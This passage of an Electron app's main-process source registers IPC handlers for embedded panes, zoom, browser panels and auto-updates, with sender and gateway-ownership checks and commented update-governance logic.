        assertMainWindowDashboard(event, "relay-crew:open-requests");
      } catch {
        return;
      }
      relayHandoff.listen(event.sender, on, seq);
    });
    // `ownHeader`: only a dashboard that says it keeps to its tab strip above
    // the pane has the Crew's page asked to draw its own header (#42922).
    ipcMain.handle("relay-crew:open-pane", async (event, endpointId, rect, viewport, ownHeader) => {
      if (!isEndpointId(endpointId)) return { ok: false, error: "INVALID_ENDPOINT" };
      const main = windows.getMainWindow();
      try {
        await assertLocalDashboard(event, "relay-crew:open-pane");
        if (main && windows.windowForWebContents(event.sender) !== main) {
          if (!event.senderFrame || event.senderFrame !== event.sender.mainFrame) {
            logGateRejection(event.sender, "relay-crew:open-pane rejected: sender is not the top frame");
            throw new Error("relay-crew:open-pane is restricted to a dashboard's top frame");
          }
          return relayHandoff.handOff(endpointId);
        }
        assertMainWindowDashboard(event, "relay-crew:open-pane");
      } catch {
        return { ok: false, error: "UNAVAILABLE" };
      }
      const parent = main;
      const bounds = paneRect(parent, rect, viewport);
      // Before any mint, like a bad ID.
      if (!bounds) return { ok: false, error: "INVALID_BOUNDS" };
      return relayCrewOpener().open(endpointId, { parent, dashboard: parent._mcView, bounds, ownHeader: ownHeader === true });
    });

    // The warm set's background load: the main window's dashboard only, and never
    // handed off, so no other window can bring the main one forward with it.
    ipcMain.handle("relay-crew:prewarm-pane", async (event, endpointId, rect, viewport, ownHeader) => {
      if (!isEndpointId(endpointId)) return { ok: false, error: "INVALID_ENDPOINT" };
      try {
        await assertLocalDashboard(event, "relay-crew:prewarm-pane");
        assertMainWindowDashboard(event, "relay-crew:prewarm-pane");
      } catch {
        return { ok: false, error: "UNAVAILABLE" };
      }
      const main = windows.getMainWindow();
      const bounds = paneRect(main, rect, viewport);
      if (!bounds) return { ok: false, error: "INVALID_BOUNDS" };
      return relayCrewOpener().prewarm(endpointId, { parent: main, dashboard: main._mcView, bounds, ownHeader: ownHeader === true });
    });

    // The calls that steer an open pane take it only from the dashboard view
    // that opened it. Synchronous, since bounds arrive on every resize. Answers
    // the pane's handle, or null and nothing changes.
    const paneForSender = (event, channel, endpointId) => {
      if (!isEndpointId(endpointId) || !relayOpener) return null;
      try {
        assertMainWindowDashboard(event, channel);
      } catch {
        return null;
      }
      const pane = relayOpener.paneFor(endpointId);
      if (!pane) return null;
      if (pane.dashboard.webContents !== event.sender) {
        logGateRejection(event.sender, `${channel} rejected: sender did not open this pane`);
        return null;
      }
      return pane.handle;
    };
    ipcMain.handle("relay-crew:pane-bounds", (event, endpointId, rect, viewport) => {
      const pane = paneForSender(event, "relay-crew:pane-bounds", endpointId);
      if (pane) pane.setBounds(paneRect(windows.getMainWindow(), rect, viewport));
    });
    // A local menu or dialog over the pane: the native view would paint above
    // it, so the pane hides while it is up (browser-view.js header note 2).
    ipcMain.handle("relay-crew:pane-overlay", (event, endpointId, active) => {
      if (typeof active !== "boolean") return;
      const pane = paneForSender(event, "relay-crew:pane-overlay", endpointId);
      if (pane) pane.setOverlay(active);
    });
    // Another tab is in front of a warm pane: it stays loaded but hidden, and
    // shows only once both this and the overlay are off.
    ipcMain.handle("relay-crew:pane-inactive", (event, endpointId, inactive) => {
      if (typeof inactive !== "boolean") return;
      const pane = paneForSender(event, "relay-crew:pane-inactive", endpointId);
      if (pane) pane.setInactive(inactive);
    });
    ipcMain.handle("relay-crew:pane-close", (event, endpointId) => {
      const pane = paneForSender(event, "relay-crew:pane-close", endpointId);
      if (pane) pane.close();
    });

    ipcMain.handle("zoom:get", (event) =>
      windows.chrome.getZoom(event.sender));
    ipcMain.handle("zoom:set", (event, factor) =>
      windows.chrome.setZoom(event.sender, factor));
    ipcMain.handle("zoom:step", (event, direction) =>
      windows.chrome.stepZoom(event.sender, direction));

    // The window façade resolves every request from event.sender and keeps the
    // native panel internals private to that owning window.
    ipcMain.handle("browser:open", (event, panelId, url) =>
      windows.browser.open(event.sender, panelId, url));
    ipcMain.handle("browser:navigate", (event, panelId, url) =>
      windows.browser.navigate(event.sender, panelId, url));
    ipcMain.handle("browser:set-bounds", (event, panelId, rect, viewport) =>
      windows.browser.setBounds(event.sender, panelId, rect, viewport));
    ipcMain.handle("browser:set-overlay", (event, panelId, active) =>
      windows.browser.setOverlay(event.sender, panelId, active));
    ipcMain.handle("browser:set-inactive", (event, panelId, value) =>
      windows.browser.setInactive(event.sender, panelId, value));
    ipcMain.handle("browser:close", (event, panelId) =>
      windows.browser.close(event.sender, panelId));
    ipcMain.handle("browser:get-state", (event, panelId) =>
      windows.browser.getState(event.sender, panelId));
    // Element annotation on the native page (human-initiated; closed op set).
    ipcMain.handle("browser:annotate", (event, panelId, op, args) =>
      windows.browser.annotate(event.sender, panelId, op, args));

    ipcMain.on("mic:denied", () => windows.security.micDenied());

    // Diagnostics accept only the sender identity and payload. The window
    // owner enforces the primary-renderer attribution rule before buffering.
    ipcMain.on("memory-sample", (event, payload) =>
      windows.diagnostics.memorySample(event.sender, payload));

    shellRegistered = true;
    return summonDashboard;
  }

  /**
   * Bind only after createMainWindow(). Binding earlier lets a keypress during
   * boot race window creation and produce a second dashboard.
   */
  function bindGlobalHotkey() {
    return bindStoredGlobalHotkey(store.get("globalHotkey"), summonDashboard);
  }

  function broadcastUpdateState(payload) {
    // Include the main-process governance verdict in every state update so
    // the renderer can distinguish a local bundled gateway (governed) from
    // a remote one connected via SSH (not governed here, regardless of stamp).
    const enriched = { ...payload, policyGoverned };
    try {
      for (const contents of webContents.getAllWebContents()) {
        if (!contents.isDestroyed()) {
          try {
            contents.send("update-state", enriched);
          } catch {
            // The view disappeared between enumeration and dispatch.
          }
        }
      }
    } catch {
      // Updating is auxiliary; an unavailable WebContents registry is benign.
    }
  }

  // The armed-update record lives in the app's store: the gateway is down when
  // the apply runs, and an interrupted quit-time apply must survive a restart.
  const updateArm = createUpdateArm({ store });

  /**
   * Initialize auto-update and register update:* IPC.
   *
   * Call this after the main window exists but BEFORE awaiting gateway.start()
   * or gateway.connect(). preload exposes updateAPI immediately, so a slow or
   * failed boot must not leave a visible button with no IPC handler behind it.
   */
  // Only the gateway this app spawned is judged by this app's version: locality
  // proves nothing (another installation's gateway, or a tunnel, can answer on
  // loopback), so the kernel must name our own child as the listener.
  const isOwnGateway = async () => {
    try {
      return windows.security.isGatewayLocalForWindow(windows.getMainWindow()) === true
        && typeof gateway.ownsLocalListener === "function"
        && (await gateway.ownsLocalListener()) === true;
    } catch { return false; }
  };
  const gatewayArm = createGatewayArm({ backendUrl, fetchGatewayAuth, cookieHeader, log: makeUpdaterLogger(log) });
  const overnightGateway = { isOwn: isOwnGateway, readSetting: () => gatewayArm.overnightSetting() };
  // No automatic download until the gateway's switch is read; see createPreferenceGate.
  const preferenceGate = overnight.createPreferenceGate({
    store,
    gateway: overnightGateway,
    onKnown: () => { if (preferenceGate.allowed() && updater) updater.check(); },
    log: makeUpdaterLogger(log),
  });

  function registerUpdater() {
    if (updaterRegistered) return updater;

    // FAIL-OPEN: updater initialization is auxiliary and must never gate the
    // gateway. Because this runs before the awaited boot, any thrown require,
    // feed parse, or updater construction error is converted to a disabled
    // handle; all update:* handlers still register against that handle.
    try {
      updater = initAutoUpdate({
        app,
        updateArm,
        gatewayArm,
        isOwnGateway,
        // A start-time apply that failed (main.js runs it before the main window).
        startupApplyError: updateArm.takeApplyError(),
        // electron-updater's AppUpdater, NOT Electron's built-in autoUpdater:
        // it generates/verifies feed metadata and also supports Linux.
        autoUpdater: require("electron-updater").autoUpdater,
        // null until a live verdict arrives: the lane then keeps the last recorded
        // one instead of reading the initial false as "no provider governs".
        isPolicyGoverned: () => (policyVerdictLive ? policyGoverned : null),
        getFlavor: () => "stable",
        getChannelPreference: () => store.get("updateChannel", ""),
        getRequiredChannel,
        // The gateway's overnight_update switch (cached in the store), never the
        // old autoDownloadUpdates key: an old OFF does not carry over.
        getAutoDownloadPreference: () => preferenceGate.allowed(),
        // A relaunch after the install is a restart: the cut chats resume on any build.
        stopGateway: () => gateway.stopForUpdate({ restart: isRelaunching() }),
        // WHY this hook precedes stopGateway: it closes the watchdog race before
        // the intentional shutdown and disarms probing throughout bundle swap.
        // auto-update invokes onInstallDispatched before awaiting stopGateway;
        // keep these as separate callbacks so that ordering remains explicit.
        // Closing the companion overlay here — before the gateway stops — keeps a
        // reconcile tick from reopening it in the window where it is still up.
        onInstallDispatched: () => {
          gateway.onInstallDispatched();
          closeCrewCompanionForUpdate();
        },
        // WHY failure recovery is active: dispatch stopped both the watchdog and
        // gateway. A failed swap does not quit, so nothing else can restore the
        // dashboard; the supervisor clears the flag, respawns, reconnects, and
        // re-arms liveness in that order. The companion closed at dispatch is
        // reopened to match — its loop self-heals once the restored gateway answers.
        onInstallFailed: () => {
          gateway.onInstallFailed();
          reopenCrewCompanionAfterUpdate();
        },
        onUpdateState: broadcastUpdateState,
        log: makeUpdaterLogger(log),
      });
    } catch (error) {
      log(
        "auto-update init failed — continuing WITHOUT auto-update: "
        + ((error && error.stack) || error),
      );
      updater = {
        check: () => {},
        download: async () => {},
        install: async () => {},
        getInfo: () => ({
          version: app.getVersion(),
          packaged: !!app.isPackaged,
        }),
        disabled: "init-failed",
      };
    }

    // disabled is a sibling on every updater handle, not part of getInfo().
    // Merge it once so Settings > About can render why updates are unavailable.
    const updaterInfo = () => ({
      ...updater.getInfo(),
      disabled: updater.disabled, policyGoverned,
      overnightFailed: overnight.failedVersion(store),
    });

    // One-way notification from the renderer: the gateway status reported that
    // a security policy provider governs this install's updates. The feed lane
    // stands down until notified the opposite. Fire-and-forget: no response
    // expected; the lane reads policyGoverned on its next scheduled check.
    //
    // Three-gate guard (assertLocalDashboard): origin, window-locality, and
    // port-owner proof. The `lsof` binary is required on Linux for gate 3;
    // it is declared as a Debian package dependency in electron/package.json.
    ipcMain.on("update:notify-policy-governed", async (_event, governed) => {
      const srcId = _event?.sender?.id ?? null;
      // Per-sender sequence: bump before awaiting so if a later notification
      // from the same sender completes the probe first, this older continuation
      // is discarded and does not overwrite the newer verdict.
      const mySeq = (senderSeq.get(srcId) ?? 0) + 1;
      senderSeq.set(srcId, mySeq);

      // Three-gate check via the shared assertLocalDashboard helper.
      try {
        await assertLocalDashboard(_event, "update:notify-policy-governed");
      } catch {
        return;
      }
      // Gate 4 — current-bundle ownership (governance handler only).
      // A second copy of the app can also hold the port as "kirocrew"; its
      // policy provider would incorrectly suppress this copy's updater.
      // Unlike assertLocalDashboard's three gates which apply to every shell
      // channel, this check is only relevant for governance, and
      // isCurrentBundleGateway returns false on Windows/dev so must not
      // run for other channels. Skip when the function is unavailable.
      if (typeof gateway.isCurrentBundleGateway === "function") {
        let isCurrentBundle = false;
        try {
          isCurrentBundle = await gateway.isCurrentBundleGateway();
        } catch { /* probe failed — fail closed */ }
        if (!isCurrentBundle) {
          log("update:notify-policy-governed ignored: running gateway belongs to a different bundle");
          return;
        }
      }
      // Reject senders that were destroyed while the probe was awaited.
      // If the window closed during assertLocalDashboard's async port probe,
      // the srcId must not be added to governanceSenders: the destroyed event
      // already fired before the add, so no cleanup listener will fire.
      if (_event?.sender?.isDestroyed?.()) {
        log("update:notify-policy-governed: sender destroyed during probe — rejecting");
        return;
      }
      // Discard if a newer notification from the same sender already landed.
      if (senderSeq.get(srcId) !== mySeq) {
        log("update:notify-policy-governed: superseded notification discarded");
        return;
      }
      const prev = policyGoverned;
      policyVerdictLive = true;
      if (governed) {
        if (srcId !== null) {
          governanceSenders.add(srcId);
          // Remove from the set when the window is destroyed so governance is
          // lifted automatically once all governing windows close.
          // Uses the captured srcId (not a live sender reference) because the
          // sender object is gone by the time destroyed fires.
          if (_event?.sender) {
            _event.sender.once("destroyed", () => {
              governanceSenders.delete(srcId);
              // On macOS the app stays alive after all windows close
              // (Cmd+W vs Cmd+Q). If this was the last window, do not clear
              // governance: the user may reopen a window and the governance
              // state re-sent by the new window's hook will re-establish it.
              // On other platforms the app exits when the last window closes,
              // so clearing is safe. Only clear when another window is open
              // or we're not on macOS.
              // Dashboard windows are BaseWindows; BrowserWindow.getAllWindows() lists none of them.
              const { BaseWindow } = electron;
              const anyOpen = BaseWindow && BaseWindow.getAllWindows().length > 0;
              if (anyOpen || process.platform !== "darwin") {
                const wasGoverned = policyGoverned;
                policyGoverned = governanceSenders.size > 0;
                // Broadcast the cleared verdict to any remaining windows so
                // their useIsPolicyGoverned can stop treating the old
                // update-state cache value as authoritative (same as the
                // explicit-false path).
                if (wasGoverned && !policyGoverned) {
                  updater?.check?.();
                }
              }
            });
          }
        }
        policyGoverned = srcId !== null ? governanceSenders.size > 0 : true;
        if (!prev) {
          // Governance just became active: trigger a check immediately so the
          // feed lane emits not-available and clears any stale "found" state.
          updater?.check?.();
        }
      } else {
        // Lift governance for this sender. Other windows may still be governed.
        if (srcId !== null) governanceSenders.delete(srcId);
        else governanceSenders.clear();
        policyGoverned = governanceSenders.size > 0;
        // On a true-to-false transition: broadcast the cleared verdict by
        // triggering a check so the renderer's update-state cache updates
        // (useIsPolicyGoverned reads policyGoverned from the broadcast).
        if (prev && !policyGoverned) {
          updater?.check?.();
        }
      }
    });
    ipcMain.handle("update:get-info", () => updaterInfo());
    ipcMain.handle("update:check", () => {
      updater.check();
      return { ok: true };
    });
    ipcMain.handle("update:download", () => {
      updater.download();
      return { ok: true };
    });
    ipcMain.handle("update:install", async () => {
      await updater.install();
      return { ok: true };
    });
    // A plain quit and relaunch with no update command of its own (D-d). It
    // quits the app, so it answers only the local dashboard. An armed update is
    // applied by the quit it triggers, and the relaunch brings the app back.
    ipcMain.handle("update:relaunch", async (event) => {
      try {
        await assertLocalDashboard(event, "update:relaunch");
      } catch {
        return { ok: false, error: "relaunch is only available from the local dashboard" };
      }
      if (typeof updater.relaunch === "function") {
        updater.relaunch();
      } else {
        app.relaunch();
        app.quit();
      }
      return { ok: true };
    });
    // Whether `update:relaunch` would accept this sender. The same check, as a
    // bare boolean, so the dashboard offers Restart now only where it works.
    ipcMain.handle("update:can-relaunch", async (event) => {
      try {
        await assertLocalDashboard(event, "update:can-relaunch");
      } catch {
        return false;
      }
      return true;
    });
    ipcMain.handle("update:set-channel", (_event, channel) => {
      const next = typeof channel === "string" ? channel : "";
      if (next !== "" && next !== "insider" && next !== "stable") {
        return { ok: false, error: `invalid channel: ${next}` };
      }
      // A required channel replaces the preference, so storing another one
      // would be a switch that does nothing. The dashboard's
      // POST /api/update/channel answers the same way (409 locked_by_policy).
      const required = getRequiredChannel();
      if (required && next !== required) {
        return {
          ok: false,
          code: "locked_by_policy",
          error: `updates follow the ${required} channel set by your organization's policy`,
          info: updaterInfo(),
        };
      }
      store.set("updateChannel", next);
      updater.check();
      return { ok: true, info: updaterInfo() };
    });
    // The switch itself is the gateway's overnight_update, which the dashboard
    // writes; the app only re-reads it here, so it has one writer.
    ipcMain.handle("update:set-auto-download", async (_event, enabled) => {
      if (typeof enabled !== "boolean") {
        return { ok: false, error: `invalid value: ${typeof enabled}` };
      }
      const isLocal = () => windows.security.isGatewayLocalForWindow(windows.getMainWindow()) === true;
      await overnight.savePreference({ store, gateway: overnightGateway, enabled, isLocal, log: makeUpdaterLogger(log) });
      if (overnight.overnightPreference(store)) updater.check();
      return { ok: true, info: updaterInfo() };
    });
    try { preferenceGate.start(); } catch (error) { log("update preference read failed: " + ((error && error.stack) || error)); }
    // Fail-open, like the updater: the overnight cycle must never gate the shell.
    if (typeof updater.pendingVersion === "function") {
      try {
        overnight.createOvernightUpdate({
          lane: updater,
          store,
          gateway: overnightGateway,
          currentVersion: () => app.getVersion(),
          // Not a .deb or .rpm, which asks for a password; Windows shows its installer window.
          canInstallUnattended: overnight.installsUnattended(process.platform, process.platform === "linux" ? resolveLinuxInstall().kind : ""),
          log: makeUpdaterLogger(log),
        }).start();
      } catch (error) { log("overnight update init failed: " + ((error && error.stack) || error)); }
    }

    updaterRegistered = true;
    return updater;
  }

  return Object.freeze({
    registerShell,
    assertLocalDashboard,
    bindGlobalHotkey,
    unregisterGlobalHotkey,
    registerUpdater,
    summonDashboard,
  });
}

module.exports = { createIpcRegistrar };
